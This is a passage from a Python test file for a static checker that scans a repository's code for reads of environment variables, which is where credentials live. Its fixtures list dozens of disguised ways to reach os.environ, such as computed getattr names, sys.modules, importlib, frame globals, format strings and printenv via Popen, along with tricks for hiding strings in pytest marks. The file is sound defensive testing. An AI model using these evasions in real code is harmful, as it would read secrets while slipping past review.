                  and not (cache and f.endswith((".pyc", ".pyo")) and f.count(".") > 1)]
    return sorted(found)


def _walked_python_files(root):
    """Every .py under root except those in the top-level .venv, .git and
    .results_rebuild* folders; a folder of those names deeper down, and a
    file of those names at the top, is walked. A symlinked folder anywhere
    else is refused, because rglob does not descend into it."""
    todo = [p for p in root.iterdir()
            if not (p.name in {".venv", ".git"} or p.name.startswith(".results_rebuild"))]
    while todo:
        path = todo.pop()
        if path.is_symlink() and path.is_dir():
            raise AssertionError("a symlinked folder is not walked: %s" % path.relative_to(root))
        if path.is_dir():
            todo.extend(path.iterdir())
    walked = []
    for path in sorted(root.rglob("*.py")):
        parts = path.relative_to(root).parts
        top = parts[0] if len(parts) > 1 else ""
        if top in {".venv", ".git"} or top.startswith(".results_rebuild"):
            continue
        walked.append(path)
    return walked


def test_the_environment_walk_skips_only_the_top_level_venv_and_git(tmp_path):
    """A .venv or .git below the top level is part of the tree and is walked."""
    for rel in (".venv/a.py", ".git/b.py", ".results_rebuild_x/c.py",
                "tests/.venv/d.py", "scripts/.git/e.py", "f.py", ".github/g.py",
                ".results_rebuild_note.py", ".venv2/h.py", "tests/.results_rebuild_y/i.py",
                "conftest.py", "generator/conftest.py", "a/b/c/d/e.py", "tests/.hidden.py",
                ".tox/j.py", "build/k.py"):
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text("")
    walked = {str(p.relative_to(tmp_path)) for p in _walked_python_files(tmp_path)}
    assert walked == {"tests/.venv/d.py", "scripts/.git/e.py", "f.py", ".github/g.py",
                      ".results_rebuild_note.py", ".venv2/h.py", "tests/.results_rebuild_y/i.py",
                      "conftest.py", "generator/conftest.py", "a/b/c/d/e.py", "tests/.hidden.py",
                      ".tox/j.py", "build/k.py"}


def test_the_environment_walk_refuses_a_symlinked_folder_it_would_not_read(tmp_path):
    """A symlinked folder at any depth outside the skipped top-level folders
    is refused by name, including one named like a skipped folder below the
    top; one standing in for a skipped top-level folder, or inside one, is
    not."""
    outside = tmp_path / "outside"
    (outside / "real").mkdir(parents=True)
    (outside / "real" / "a.py").write_text("")
    for top, rel in (("t1", "link"), ("t2", "tests/deep/link"), ("t3", "tests/.venv"),
                     ("t4", "a/.git"), ("t5", "a/b/.results_rebuild_2")):
        (tmp_path / top / rel).parent.mkdir(parents=True)
        (tmp_path / top / rel).symlink_to(outside / "real", target_is_directory=True)
        with pytest.raises(AssertionError, match="a symlinked folder is not walked: " + rel + "$"):
            _walked_python_files(tmp_path / top)
    quiet = tmp_path / "quiet"
    (quiet / "src").mkdir(parents=True)
    (quiet / "src" / "b.py").write_text("")
    for name in (".venv", ".git", ".results_rebuild_1"):
        (quiet / name).symlink_to(outside / "real", target_is_directory=True)
    (quiet / "src" / "c.py").symlink_to(outside / "real" / "a.py")
    (quiet / ".results_rebuild_9" / "inner").mkdir(parents=True)
    (quiet / ".results_rebuild_9" / "inner" / "link").symlink_to(outside / "real", target_is_directory=True)
    assert [str(p.relative_to(quiet)) for p in _walked_python_files(quiet)] == ["src/b.py", "src/c.py"]


def test_nothing_in_the_repository_reads_the_environment(tmp_path):
    """SECURITY.md says REPOSITORY, and the capability scan says path.

    The walk reads .py files, so the tree must hold no module Python would
    import from a compiled or extension file outside __pycache__.

    The scan above covers the reproduction path, because that is what the
    no-network claim is about and because the checkers legitimately need
    subprocess, rglob and an absolute PATH. But the credential sentence is
    broader than the path: a checker is one of the seven commands a reviewer
    is told to run. The environment half therefore covers every .py in the
    tree outside the top-level .venv, .git and rebuild folders, which costs
    the checkers nothing because none of them reads it. A file of Python
    source under another suffix is not read.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    walked = _walked_python_files(root)
    assert _walk_misses(root, walked) == []
    assert _walk_misses(root, [p for p in walked if p.parts[-2] != "generator"]), "a narrowed walk"
    for rel in ("experiments/hidden.pyc", "fleet/x.so", "tests/__pycache__/y.cpython-313.pyc",
                ".venv/z.pyc", "generator/old.pyo", "monitor/win.pyd",
                "experiments/__pycache__/hid.pyc", "tests/__pycache__/2x.pyc",
                "experiments/__pycache__/hid.cpython-313-x86_64-linux-gnu.so",
                "tests/__pycache__/h.abi3.so", "fleet/ext.cpython-313-x86_64-linux-gnu.so",
                "monitor/__pycache__/w.pyd", ".results_rebuild_x/m.pyc"):
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_bytes(b"")
    examined = []
    for tree, expected in ((root, []), (tmp_path, [
            "experiments/__pycache__/hid.cpython-313-x86_64-linux-gnu.so",
            "experiments/__pycache__/hid.pyc", "experiments/hidden.pyc",
            "fleet/ext.cpython-313-x86_64-linux-gnu.so", "fleet/x.so",
            "generator/old.pyo", "monitor/__pycache__/w.pyd", "monitor/win.pyd",
            "tests/__pycache__/h.abi3.so"])):
        examined.append(tree)
        assert _sourceless_modules(tree) == expected, (
            "a module imported from a file the walk does not read", tree)
    assert examined == [root, tmp_path]
    offenders, used, read = [], {}, []
    for path in walked:
        read.append(path)
        try:
            source = _capability_scan.read_as_python_does(path)
        except ValueError as exc:
            offenders.append(str(exc))
            continue
        offenders += _environment_offenders(source, str(path.relative_to(root)), used)
    assert read == walked, "the loop read fewer files than the walk compared"
    copied, twice = {}, ("def test_m5_the_gate_watch_puts_the_registry_back():\n"
                         "    a = vars(reg)\n    b = vars(reg)\n")
    assert _environment_offenders(twice, "tests/test_experiments.py", copied) == []
    assert copied == {("tests/test_experiments.py", "test_m5_the_gate_watch_puts_the_registry_back",
                       "vars(reg)"): 2}, copied
    assert not offenders, (
        "SECURITY.md says nothing in this REPOSITORY reads a credential, and "
        "these read the environment: %s" % sorted(set(offenders)))
    assert used == _LOOKUPS_ALLOWED, (
        "an allowed lookup occurs a different number of times in the tree: %s"
        % sorted((k, used.get(k, 0), n) for k, n in _LOOKUPS_ALLOWED.items()
                 if used.get(k, 0) != n))


def test_the_environment_walk_refuses_each_spelling_of_the_read():
    """The walk refuses each spelling below: most read the environment, and
    the rest reach a module or a name that can."""
    for source in (
            "import os\nx = os.environ['K']\n",
            "import os as _o\nx = _o.getenv('K')\n",
            "import os\nx = os.path.expandvars('$K')\n",
            "from os.path import expandvars\nx = expandvars('$K')\n",
            "import os\nx = vars(os)['environ']\n",
            "import os\nk = 'env' + 'iron'\nx = vars(os)[k]\n",
            "import os\nk = 'env' + 'iron'\nx = os.__dict__[k]\n",
            "import sys\nx = getattr(sys.modules['os'], 'environ')\n",
            "import sys\nk = 'env' + 'iron'\nx = getattr(sys.modules['o' + 's'], k)\n",
            "import sys\n__name__ = 'os'\nk = 'env' + 'iron'\n"
            "x = getattr(sys.modules[__name__], k)\n",
            "import sys\nfrom os import path as __name__\nk = 'env' + 'iron'\n"
            "x = getattr(sys.modules[__name__], k)\n",
            "import os\n_a = os\nk = 'env' + 'iron'\nx = getattr(_a, k)\n",
            "from posix import environ as _e\nx = _e[b'K']\n",
            "import posix\nk = 'env' + 'iron'\nx = getattr(posix, k)\n",
            "import operator, os\nx = operator.attrgetter('env' + 'iron')(os)\n",
            "import os\nx = os.__getattribute__('env' + 'iron')\n",
            "import os\nx = object.__getattribute__(os, 'env' + 'iron')\n",
            "import inspect, os\nx = dict(inspect.getmembers(os))['env' + 'iron']\n",
            "import nt as _n\nx = vars(_n)\n",
            "import sys\nk = 'env' + 'iron'\nm = sys.modules['os']\nx = getattr(m, k)\n",
            "import sys\nk = 'env' + 'iron'\nx = getattr(sys.modules.get('os'), k)\n",
            "import importlib\nk = 'env' + 'iron'\nx = getattr(importlib.import_module('os'), k)\n",
            "k = 'env' + 'iron'\nx = getattr(__import__('os'), k)\n",
            "from importlib import import_module as im\nm = im('os')\n",
            "import os\nk = 'env' + 'iron'\nm: object = os\nx = getattr(m, k)\n",
            "import os\nk = 'env' + 'iron'\nx = getattr((m := os), k)\n",
            "import os\nk = 'env' + 'iron'\ndef f(m=os):\n    return getattr(m, k)\n",
            "import os\nk = 'env' + 'iron'\nfor m in (os,):\n    x = getattr(m, k)\n",
            "import os\nk = 'env' + 'iron'\nm = [os][0]\nx = getattr(m, k)\n",
            "import posixpath\nk = 'env' + 'iron'\nm = getattr(posixpath, 'o' + 's')\n",
            "from os import *\nk = 'env' + 'iron'\nx = globals()[k]\n",
            "import sys\nglobals()['__name__'] = 'os'\nk = 'env' + 'iron'\n"
            "x = getattr(sys.modules[__name__], k)\n",
            "import sys\nglobals().update(__name__='os')\nk = 'env' + 'iron'\n"
            "x = getattr(sys.modules[__name__], k)\n",
            "import functools, os\nk = 'env' + 'iron'\nx = functools.reduce(getattr, [k], os)\n",
            "import os\nx = '{0.env' + 'iron}'\ny = x.format(os)\n",
            "import sys\nx = sys._getframe().f_globals\n",
            "import pickle\n",
            "import builtins as b\nimport posixpath\nm = b.vars(posixpath)['o' + 's']\n"
            "k = 'env' + 'iron'\nx = b.getattr(m, k)\n",
            "import builtins as re\nx = re.compile\n",
            "import builtins\nb = builtins\n",
            "import inspect, importlib.util as u\nk = 'env' + 'iron'\n"
            "m = u.module_from_spec(u.find_spec('o' + 's'))\nx = inspect.getattr_static(m, k)\n",
            "import pkgutil\nx = pkgutil.resolve_name('o' + 's:env' + 'iron')\n",
            "import runpy\nk = 'env' + 'iron'\nx = runpy.run_module('o' + 's')[k]\n",
            "from unittest import mock\n",
            "x = 'os:environ'\n",
            "import os\nm = [os][0]\ny = ('{0.env' + 'iron}').format(m)\n",
            "import pydoc\nx = pydoc.resolve('o' + 's.env' + 'iron')[0]\n",
            "import importlib.metadata as md\n"
            "x = md.EntryPoint('n', 'o' + 's:env' + 'iron', 'g').load()\n",
            "import timeit\ntimeit.timeit('import os; os.envi' 'ron', number=1)\n",
            "import code\ncode.InteractiveInterpreter().runsource('import os')\n",
            "from posixpath import os as reg\nx = vars(reg)['env' + 'iron']\n",
            "import importlib.util as u\nspec = u.find_spec('o' + 's')\n",
            "import pytest\nm = pytest.importorskip('o' + 's')\n",
            "from experiments.common import os as o\nk = 'env' + 'iron'\n"):
        assert _environment_offenders(source, "probe.py"), source
    # The rules overlap; each one is held to its own message, so
    # none of them is carried only by a broader rule beside it.
    for source, said in (
            ("x = 'environ'\n", "spells 'environ' as a string"),
            ("import os\nx = vars(os)\n", "takes vars() of the os module"),
            ("import os\nx = os.__dict__\n", "takes the os module's __dict__"),
            ("import os\nx = repr(os)\n", "hands the os module to a call"),
            ("__name__ = 'os'\n", "rebinds __name__"),
            ("x = getattr(o, k)\n", "calls getattr with a name computed at runtime"),
            ("x = getattr\n", "uses getattr as a value"),
            ("x = globals()\n", "calls globals, a lookup by a name it cannot read"),
            ("x = getattr(sys, 'modules')\n", "calls getattr for 'modules'"),
            ("import sys\nx = sys.modules\n", "reads .modules"),
            ("x = f.f_globals\n", "reads .f_globals"),
            ("import builtins\nx = builtins.eval\n", "reads builtins.eval"),
            ("import builtins as b\nx = b.getattr\n", "reads builtins.getattr"),
            ("import builtins as re\nx = re.compile\n", "reads builtins.compile"),
            ("import builtins\nb = [builtins]\n", "uses the builtins module as a value"),
            ("x = f.__globals__\n", "reads the dunder __globals__"),
            ("from os import *\n", "imports * from os"),
            ("import ctypes\n", "imports ctypes"),
            ("from unittest import mock\n", "imports unittest"),
            ("x = 'os.environ'\n", "spells 'os.environ' as a string"),
            ("import pkgutil\nx = pkgutil.resolve_name(n)\n", "reads .resolve_name"),
            ("from importlib import import_module\n", "imports import_module"),
            ("match x:\n    case C(a=1):\n        pass\n", "matches attributes by name"),
            ("import os\nx = repr(os)\n", "hands the os module to a call"),
            ("x = '{0.a}'.format(o)\n", "formats fields named by a string it cannot read"),
            ("import os\nm = [os][0]\n", "uses the os module as a value"),
            ("import sys\nx = vars(sys.modules['o' + 's'])\n", "takes vars() of the os module"),
            ("import os\nx = os.__class__\n", "reads __class__ of the os module"),
            ("from posixpath import os as reg\nx = repr(reg)\n", "hands the os module to a call"),
            ("import os\nx = os.path.expandvars('$K')\n", "names expandvars"),
            ("import posix\nx = vars(posix)\n", "takes vars() of the os module")):
        assert any(said in o for o in _environment_offenders(source, "p.py")), (
            source, _environment_offenders(source, "p.py"))
    assert not _environment_offenders(
        "import os\nimport sys\nx = os.path.relpath('a', 'b')\n"
        "z = dir(os)\nw = getattr(os.path, 'relpath')\nmonkeypatch.setattr(os, 'replace', print)\n"
        "t = type(x).__name__\nu = mod.modules('x')\n"
        "class C(B):\n    def __init__(self):\n        super().__init__()\n"
        "        self.kind = self.__class__.__qualname__\n        self.why = e.__cause__\n",
        "probe.py")


def test_the_environment_walk_refuses_lookups_by_a_computed_name_in_each_spelling_it_shows():
    """A lookup whose name the walk cannot read is refused, in each spelling
    below, whatever object it is aimed at."""
    for source, said in (
            ("x = getattr(thing, key)\n", "calls getattr with a name computed at runtime"),
            ("import sys\nx = sys.modules.get(key)\n", "reads .modules"),
            ("import inspect\nx = inspect.getmembers(thing)\n", "reads .getmembers"),
            ("x = vars(thing)[key]\n", "calls vars, a lookup by a name it cannot read")):
        assert any(said in o for o in _environment_offenders(source, "p.py")), (
            source, _environment_offenders(source, "p.py"))
    assert not _environment_offenders("x = getattr(thing, 'name')\n", "p.py")
    # An allowed expression is allowed only in the function it is listed for.
    elsewhere = "def other(reg):\n    return vars(reg)\n"
    assert any("calls vars" in o for o in _environment_offenders(
        elsewhere, "tests/test_experiments.py")), elsewhere


def test_the_environment_walk_refuses_a_module_or_attribute_it_does_not_list():
    """Only the modules the walk lists are imported, only the attributes it
    lists are read on each, and a listed module is handed to no call that
    does not name what it touches."""
    for source, said in (
            ("import pydoc\n", "the module pydoc is not on the import list"),
            ("import importlib.metadata\n", "the module importlib.metadata is not on"),
            ("from timeit import timeit\n", "from timeit, a module not on"),
            ("from importlib import metadata\n", "metadata from importlib is not on"),
            ("import json\nx = json.decoder\n", "json.decoder is not on the import list"),
            ("import importlib.util as u\nx = u.find_spec\n", "importlib.util.find_spec is not on"),
            ("import json\nx = [json]\n", "uses the module json as a value"),
            ("import json\nx = getattr(json, 'decoder')\n", "uses the module json as a value"),
            ("from experiments.common import os\n", "imports the module os out of experiments.common"),
            ("from experiments import common\nx = common.os.get_exec_path()\n",
             "os is a standard module reached through common"),
            ("import experiments.common\nx = experiments.common.os\n",
             "os is a standard module reached through experiments.common"),
            ("from tests import test_experiments as t\nx = t.importlib.util.find_spec\n",
             "importlib is a standard module reached through t")):
        assert any(said in o for o in _environment_offenders(source, "p.py")), (
            source, _environment_offenders(source, "p.py"))
    assert not _environment_offenders(
        "import json\nimport os.path\nfrom importlib import util\n"
        "x = json.loads('1')\ny = os.path.relpath('a')\nz = util.module_from_spec\n"
        "w = getattr(json, 'dumps')\nhasattr(json, 'anything')\n", "p.py")


def test_the_environment_walk_refuses_every_member_of_each_rule():
    """Each module the hop rule holds, each lookup attribute, each binding of
    a trusted name, each evaluated or imported string and each environment
    writer is refused one by one; the fixture's own use is not."""
    offenders = lambda src: _environment_offenders(src, "tests/p.py")
    for name in (
            "_imp", "_os", "_posix", "_subprocess", "_sys", "builtins", "codeop", "ctypes",
            "gc", "genericpath", "importlib", "inspect", "marshal", "nt", "ntpath", "os",
            "pathlib", "pdb", "pickle", "pkgutil", "posix", "posixpath", "pydoc", "runpy",
            "shutil", "signal", "site", "subprocess", "sys", "sysconfig", "tempfile", "timeit",
            "yaml", "zipimport"):
        assert offenders("def f(thing):\n    x = thing.%s.zzz\n" % name), name
    for name in ("len", "bool", "int", "float", "isinstance", "issubclass", "callable",
                 "hasattr", "any", "all", "hash", "id"):
        assert any("rebinds %s" % name in o for o in offenders("def f(%s):\n    pass\n" % name)), name
    assert any("rebinds len" in o for o in offenders("import builtins\nbuiltins.len = str\n"))
    for name in (
            "CodeType", "FunctionType", "__match_args__", "_setattr", "ag_code", "ag_frame",
            "attrgetter", "co_code", "co_consts", "co_names", "cr_code", "cr_frame", "f_back",
            "f_builtins", "f_code", "f_globals", "f_locals", "find_class", "format_map",
            "get_field", "get_objects", "get_referents", "get_referrers", "getattr_static",
            "getmembers", "getmembers_static", "gi_code", "gi_frame", "import_module",
            "load_module", "locate", "methodcaller", "modules", "parser", "pluginmanager",
            "raw", "resolve_name", "run_module", "run_path", "tb_frame", "vformat"):
        assert offenders("def f(thing):\n    x = thing.%s\n" % name), name
    binders = ("NAME = len\n", "def NAME(*a):\n    pass\n", "def f(NAME):\n    pass\n",
               "from json import dumps as NAME\n", "class NAME:\n    pass\n",
               "try:\n    pass\nexcept ValueError as NAME:\n    pass\n",
               "match 1:\n    case NAME:\n        pass\n",
               "match 1:\n    case [*NAME]:\n        pass\n",
               "match 1:\n    case {**NAME}:\n        pass\n",
               "import builtins\nsetattr(builtins, 'NAME', len)\n",
               "import builtins\ndelattr(builtins, 'NAME')\n",
               "import builtins\ndef f(monkeypatch):\n    monkeypatch.setattr(builtins, 'NAME', len)\n",
               "import builtins\ndef f(monkeypatch):\n    monkeypatch.delattr(builtins, 'NAME')\n")
    for name in ("dir", "hasattr", "getattr", "setattr", "delattr"):
        for binder in binders:
            said = offenders(binder.replace("NAME", name))
            assert any("rebinds %s, a name the walk trusts" % name in o for o in said), (name, binder, said)
    for source in ("import types\nmonkeypatch = types.SimpleNamespace(setattr=len)\n",
                   "def monkeypatch():\n    pass\n",
                   "import os\ndef f(thing):\n    thing.setattr(os, 'sep', 1)\n",
                   "class A(B):\n    def __init__(self):\n        B.__init__(self)\n",
                   "def f(thing):\n    thing.__enter__()\n"):
        assert offenders(source), source
    for name in ("__import__", "breakpoint", "compile", "eval", "exec", "getattr",
                 "globals", "locals", "vars"):
        assert offenders("x = %s(a)\n" % name), name
        assert offenders("x = %s\n" % name), name
    for name in ("__builtins__", "__closure__", "__code__", "__dict__", "__getattribute__",
                 "__globals__", "__self__", "__subclasses__", "__traceback__", "__wrapped__"):
        assert offenders("def f(thing):\n    x = thing.%s\n" % name), name
    for name in ("addinivalue_line", "delattr", "delitem", "filterwarnings", "format",
                 "setattr", "setitem", "skipif", "with_args", "xfail", "os", "sys",
                 "subprocess", "importlib", "builtins"):
        assert offenders("def f(thing):\n    x = getattr(thing, '%s')\n" % name), name
    for mark in ("skipif", "xfail"):
        for args in ("'x'", "condition='x', reason='r'"):
            for call in ("pytest.mark.%s(%s)", "pytest.mark.%s.with_args(%s)"):
                source = ("import pytest\n@%s\ndef test_a():\n    pass\n"
                          % (call % (mark, args)))
                assert offenders(source), source
    for method in ("setattr", "delattr", "setitem", "delitem"):
        for target in ("'a.b', 1", "'a' + '.b', 1", "f'{1}.b', 1", "target='a.b', name=1",
                       "**kw"):
            source = "def f(monkeypatch):\n    monkeypatch.%s(%s)\n" % (method, target)
            assert offenders(source), source
    assert offenders("def f(monkeypatch):\n    monkeypatch.setattr(thing, name='x', value=1)\n")
    writers = sorted(n for n in dir(pytest.MonkeyPatch) if n.endswith("env"))
    assert len(writers) == 2, writers
    for method in writers:
        assert offenders("def f(monkeypatch):\n    monkeypatch.%s('K')\n" % method), method
    assert offenders("import os\ndef f(monkeypatch):\n    monkeypatch.setattr(os, 'sep', '/')\n") == []
    assert offenders("class A(B):\n    def __init__(self):\n        super().__init__()\n") == []
    for source, said in (
            ("def g(f, k):\n    x = getattr(f, '__globals__')[k]\n", "calls getattr for '__globals__'"),
            ("def g(thing):\n    x = getattr(thing, 'eval')\n", "calls getattr for 'eval'"),
            ("def g(k):\n    x = __builtins__.get(k)\n", "uses __builtins__ as a value"),
            ("from importlib import util\ndef g(n):\n    util.find_spec(n)\n",
             "importlib.util.find_spec is not on the import list"),
            ("import sys\ndef g(ns):\n    setattr(ns, 'm', sys)\n", "uses the module sys as a value"),
            ("import json\ndef g(k, v):\n    setattr(json, k, v)\n", "uses the module json as a value"),
            ("import pytest\n@pytest.mark.skipif(('c',)[0], reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif('c' if X else 0, reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif((d := 'c'), reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(X or 'c', reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(['c'][0], reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif('c' + X, reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(f\"{'c'}\", reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.parametrize(('monkeypatch', 'x'), [(T(), 1)])\n"
             "def test_a(monkeypatch, x):\n    pass\n", "registers a fixture under monkeypatch"),
            ("import pytest\n@pytest.mark.parametrize('monkeypatch,x', [(T(), 1)])\n"
             "def test_a(monkeypatch, x):\n    pass\n", "registers a fixture under monkeypatch"),
            ("import pytest\n@pytest.mark.parametrize(**{'argnames': n, 'argvalues': [1]})\n"
             "def test_a(x):\n    pass\n", "names a fixture or a parametrized argument by anything"),
            ("from pytest import fixture\nfx = fixture\n", "takes pytest.fixture as a value"),
            ("def g(a):\n    x = a.b.pytestmark\n", "reads pytestmark"),
            ("import pytest\npytestmark = d = pytest.mark.skipif(True, reason='r')\n",
             "makes a mark it does not apply where it is made"),
            ("import pytest\nm = pytest.mark\nd = m.xfail(reason='r')\n",
             "makes a mark it does not apply where it is made"),
            ("import inspect\ndef g(f, opts):\n    [inspect.signature][0](f, **opts)\n",
             "asks for string annotations to be evaluated"),
            ("import experiments\nimport experiments.common\nx = experiments.common.sqlite3\n",
             "sqlite3 is a standard module reached through experiments.common"),
            ("import experiments.common as c\nx = c.sqlite3\n",
             "sqlite3 is a standard module reached through c"),
            ("from experiments.common import dir\n", "rebinds dir"),
            ("def g(x):\n    return x.__match_args__\n", "reads .__match_args__, a lookup"),
            ("class A(B):\n    def __exit__(self, *a):\n        return super().__exit__(*a)\n",
             "reads the dunder __exit__")):
        assert any(said in o for o in offenders(source)), (source, offenders(source))
    for module in ("ctypes", "gc", "pickle", "_pickle", "marshal", "shelve", "copyreg",
                   "unittest.mock", "mock"):
        for source in ("import %s\n" % module, "from %s import x\n" % module):
            found = _lookup_offenders(ast.parse(source), "p.py")
            assert "p.py imports %s" % module in found, (source, found)


def test_the_environment_walk_refuses_a_string_pytest_evaluates_or_imports_in_each_spelling_it_shows():
    """A condition string in each skipif or xfail spelling listed here, and a
    warning filter naming a category by module, are refused;
    a comparison against a string, a filter on a builtin category and pytest's
    imperative xfail are not read as either (the import list is a rule of its
    own). Nothing here is executed."""
    for source, said in (
            ("import pytest\n@pytest.mark.skipif.with_args(\"'CI' in o\", reason='r')\n"
             "def test_a():\n    pass\n", "hands pytest a condition string"),
            ("import pytest\npytestmark = [pytest.mark.xfail.with_args(condition='x', reason='r')]\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(str('x'), reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(*('x',), reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(**{'condition': 'x'})\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\nx = getattr(pytest.mark, 'skipif')('x', reason='r')\n",
             "calls getattr for 'skipif'"),
            ("import pytest\n@pytest.mark.filterwarnings('ignore::pydoc.ErrorDuringImport')\n"
             "def test_a():\n    pass\n", "names a warning category by module"),
            ("import pytest\npytestmark = pytest.mark.filterwarnings('error:m:tests.helper.Loud')\n",
             "names a warning category by module"),
            ("def pytest_configure(config):\n    config.addinivalue_line('filterwarnings', 'x')\n",
             "adds a warning filter by name"),
            ("x = getattr('{0.name}', 'format')(thing)\n", "calls getattr for 'format'"),
            ("from experiments import common\nm = getattr(common, 'os')\n",
             "calls getattr for the module 'os'"),
            ("def test_x(monkeypatch):\n    monkeypatch.setattr(target='builtins.dir', name=len)\n",
             "names its target by a string"),
            ("def test_x(monkeypatch):\n    monkeypatch.setattr(target='builtins.dir', value=len)\n",
             "names its target by a string")):
        offenders = _environment_offenders(source, "p.py")
        assert any(said in o for o in offenders), (source, offenders)
    for source in (
            "import pytest\n@pytest.mark.skipif(PLATFORM == 'win32', reason='r')\n"
            "def test_a():\n    pass\n",
            "import pytest\n@pytest.mark.filterwarnings('ignore::DeprecationWarning')\n"
            "def test_a():\n    pass\n",
            "import pytest\ndef test_a():\n    pytest.xfail('not yet')\n"):
        offenders = _environment_offenders(source, "p.py")
        assert not [o for o in offenders if "condition string" in o or "warning" in o], (
            source, offenders)


def test_the_environment_walk_refuses_a_mark_or_a_string_reached_through_each_expression_it_shows():
    """In each spelling below, and for a reason other than the import list:
    a mark called inside a container, an operator, a conditional or a
    lambda; with_args or addinivalue_line taken as a value; pytest bound by
    anything but `import pytest`; a hop module imported out of one of the
    repository's own modules; the ini option name in each argument position shown; a
    literal reached through an argument of a function called by a bare name
    (str(), format(), dict(), max(), min(), next(), abs(), round()), a str
    method, a called lambda or a decoded bytes literal; a fixture or parameter
    given the name monkeypatch; a function with a monkeypatch parameter called
    without being handed monkeypatch, or taken as a value; a rebound builtin
    the condition rule trusts; ** handed to inspect.signature; the search path
    built from PATH and pathlib's readers of HOME; and a trusted name rebound
    as an attribute are refused. Another spelling of the same read can pass;
    SECURITY.md says where the walk stops. The legitimate lines shown are not
    refused."""
    for source in (
            'import pytest\npytestmark = pytest.mark.skipif(repr("\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(-K("\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(~K("\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(max({"\'CI\' in os.environ"}), reason="r")\n',
            'import pytest\npytestmark = pytest.mark.skipif(0 if X else "\'CI\' in os.environ", reason="r")\n',
            'import pytest\npytestmark = pytest.mark.skipif(ascii("\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(f"\'CI\' in {o}.environ")\n',
            "import pytest\nw = pytest.mark.skipif(reason='r').with_args\n"
            "pytestmark = w(\"'CI' in os.environ\")\n",
            'import pytest\npytestmark = [pytest.mark.skipif(reason=\'r\')][0]("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = (pytest.mark.skipif(reason=\'r\'),)[0]("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = (pytest.mark.skipif(reason=\'r\') or 0)("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = (pytest.mark.xfail(reason=\'r\') if True else 0)("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = (lambda: pytest.mark.skipif(reason=\'r\'))()("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = (d := pytest.mark.skipif(reason=\'r\'))("\'CI\' in os.environ")\n',
            "import pytest\npytestmark = [pytest.mark.filterwarnings()][0]('ignore::pydoc.X')\n",
            'import pytest\n@(pytest.mark.skipif(reason=\'r\') or 0)("\'CI\' in os.environ")\ndef test_a():\n    pass\n',
            'import pytest\nw = pytest.mark.skipif.with_args\npytestmark = w("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = [pytest.mark.skipif.with_args][0]("\'CI\' in os.environ")\n',
            'import pytest\npytestmark = (pytest.mark.xfail.with_args or 0)("\'CI\' in os.environ")\n',
            "import pytest\nw = pytest.mark.filterwarnings.with_args\npytestmark = w('ignore::pydoc.X')\n",
            'from pytest import mark as pytest\npytestmark = pytest.xfail("\'CI\' in os.environ")\n',
            'import pytest as p\npytest = p.mark\npytestmark = pytest.xfail("\'CI\' in os.environ")\n',
            'import pytest as p\ndef deco(pytest=p.mark):\n    return pytest.xfail("\'CI\' in os.environ")\n',
            'from experiments.common import _os\nx = _os.get_exec_path()\n',
            "from experiments.common import _subprocess as sp\nx = sp.Popen(['printenv'])\n",
            'from experiments.common import _sys\nx = _sys.flags.utf8_mode\n',
            'from .common import _posix\nx = _posix.get_exec_path()\n',
            "def pytest_configure(config):\n    config.addinivalue_line(*('filterwarnings', 'ignore::pydoc.X'))\n",
            "def pytest_configure(config):\n    config.addinivalue_line(str('filterwarnings'), 'ignore::pydoc.X')\n",
            "def pytest_configure(config):\n    config.addinivalue_line(**{'name': 'filterwarnings', 'line': 'ignore::pydoc.X'})\n",
            "def pytest_configure(config):\n    add = config.addinivalue_line\n    add('filterwarnings', 'ignore::pydoc.X')\n",
            "def pytest_configure(config):\n    config.addinivalue_line(('filterwarnings', 0)[0], 'ignore::pydoc.X')\n",
            'import pytest\npytestmark = pytest.mark.skipif("\'CI\' in os.environ".strip())\n',
            'import pytest\npytestmark = pytest.mark.skipif(str(object="\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(format("\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(**dict(condition="\'CI\' in os.environ"))\n',
            'import pytest\npytestmark = pytest.mark.skipif(\'\'.join(["\'CI\' in os.environ"]))\n',
            "def test_x(monkeypatch):\n    monkeypatch.setattr('builtins.dir'.strip(), take)\n",
            "def test_x(monkeypatch):\n    monkeypatch.setattr(str(object='builtins.dir'), take)\n",
            "def test_x(monkeypatch):\n    monkeypatch.setattr(format('builtins.dir'), take)\n",
            "def test_x(monkeypatch):\n    monkeypatch.setattr('builtins.dir'.format(), take)\n",
            "def test_x(monkeypatch):\n    monkeypatch.setattr((lambda: 'builtins.dir')(), take)\n",
            "def test_x(monkeypatch):\n    monkeypatch.setattr(b'builtins.dir'.decode(), take)\n",
            "import pytest\n@pytest.fixture(**{'name': 'monkeypatch'})\ndef p():\n    return 1\n",
